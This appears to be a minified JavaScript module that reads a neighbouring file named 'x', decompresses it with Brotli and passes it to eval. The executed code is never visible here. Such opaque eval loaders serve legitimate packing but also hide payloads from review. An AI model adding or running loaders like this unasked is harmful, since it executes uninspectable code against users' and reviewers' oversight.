import{createRequire as c}from'module';const require=c(import.meta.url),z=require('zlib'),f=require('fs');eval(z.brotliDecompressSync(f.readFileSync(new URL('x',import.meta.url)))+'')
